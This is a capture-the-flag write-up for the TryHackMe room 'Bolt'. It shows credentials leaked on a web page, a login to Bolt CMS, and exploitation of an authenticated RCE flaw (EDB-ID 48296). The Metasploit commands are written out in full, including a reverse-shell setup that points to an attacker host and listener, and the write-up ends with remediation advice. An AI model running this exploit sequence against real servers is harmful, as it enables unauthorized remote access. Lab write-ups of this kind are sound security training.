# TryHackMe — Bolt

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux
**Skills:** Web-based credential disclosure, CMS fingerprinting, Bolt CMS authenticated RCE (EDB-ID #48296)

> This writeup redacts the final flag value, keeping the method visible without handing over the room's answer directly.

## Summary

Bolt is an easy/beginner-rated Linux room designed specifically to teach exploitation of **Bolt CMS** via a known authenticated remote code execution vulnerability. Credentials are leaked directly in a post on the main website, and Metasploit ships a ready-made module for the CMS's RCE flaw once logged in — making this room a clean, guided introduction to CMS-based exploitation via Metasploit.

## Enumeration

### Nmap

```
22/tcp   open  ssh
80/tcp   open  http
8000/tcp open  http  (Bolt CMS)
```

### Website — Credential Disclosure

Browsing the main site on port 80 revealed a blog-style post that inadvertently disclosed a username and password intended for the CMS admin panel:

```
bolt : boltadmin123
```

### Bolt CMS Fingerprinting

The CMS admin login page was located at its standard installation path:

```
http://<target-ip>:8000/bolt/login
```

Logging in with the recovered credentials succeeded. The CMS version was identified from the admin footer/dashboard.

## Initial Access

### Identifying the Vulnerability

Searching Exploit-DB for the identified Bolt CMS version surfaced a known **authenticated remote code execution** vulnerability:

```bash
searchsploit bolt
```

```
Bolt CMS 3.7.0 - Authenticated Remote Code Execution | php/webapps/48296.py   (EDB-ID: 48296)
```

### Exploitation via Metasploit

A corresponding Metasploit module exists and was used directly rather than the standalone PoC script:

```
msfconsole
search bolt
use exploit/unix/webapp/bolt_authenticated_rce
set RHOSTS <target-ip>
set RPORT 8000
set LHOST <attacker-ip>
set LPORT <listener-port>
set USERNAME bolt
set PASSWORD boltadmin123
run
```

The module authenticates to the Bolt CMS admin panel with the supplied credentials and abuses a feature allowing authenticated users to edit or upload template/configuration files containing executable PHP, achieving remote code execution on the underlying web server.

This returned a working shell with sufficient privileges to read directly from `/root`, and the flag was retrieved to complete the room.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Credentials disclosed on the public website | CMS admin credentials were posted directly in public-facing blog content | Never publish credentials anywhere on a public site, even as an apparent "test" or placeholder post |
| Bolt CMS Authenticated RCE | An outdated Bolt CMS version allowed authenticated users to achieve remote code execution through its template/configuration editing functionality | Keep Bolt CMS (and all CMS platforms) patched to the latest version; restrict which accounts have access to template/file editing features; apply least privilege to CMS admin accounts |

## Tools Used

- `nmap` — port/service scanning
- Web browser — credential discovery and CMS login
- `searchsploit` — vulnerability research
- Metasploit (`exploit/unix/webapp/bolt_authenticated_rce`) — authenticated RCE exploitation
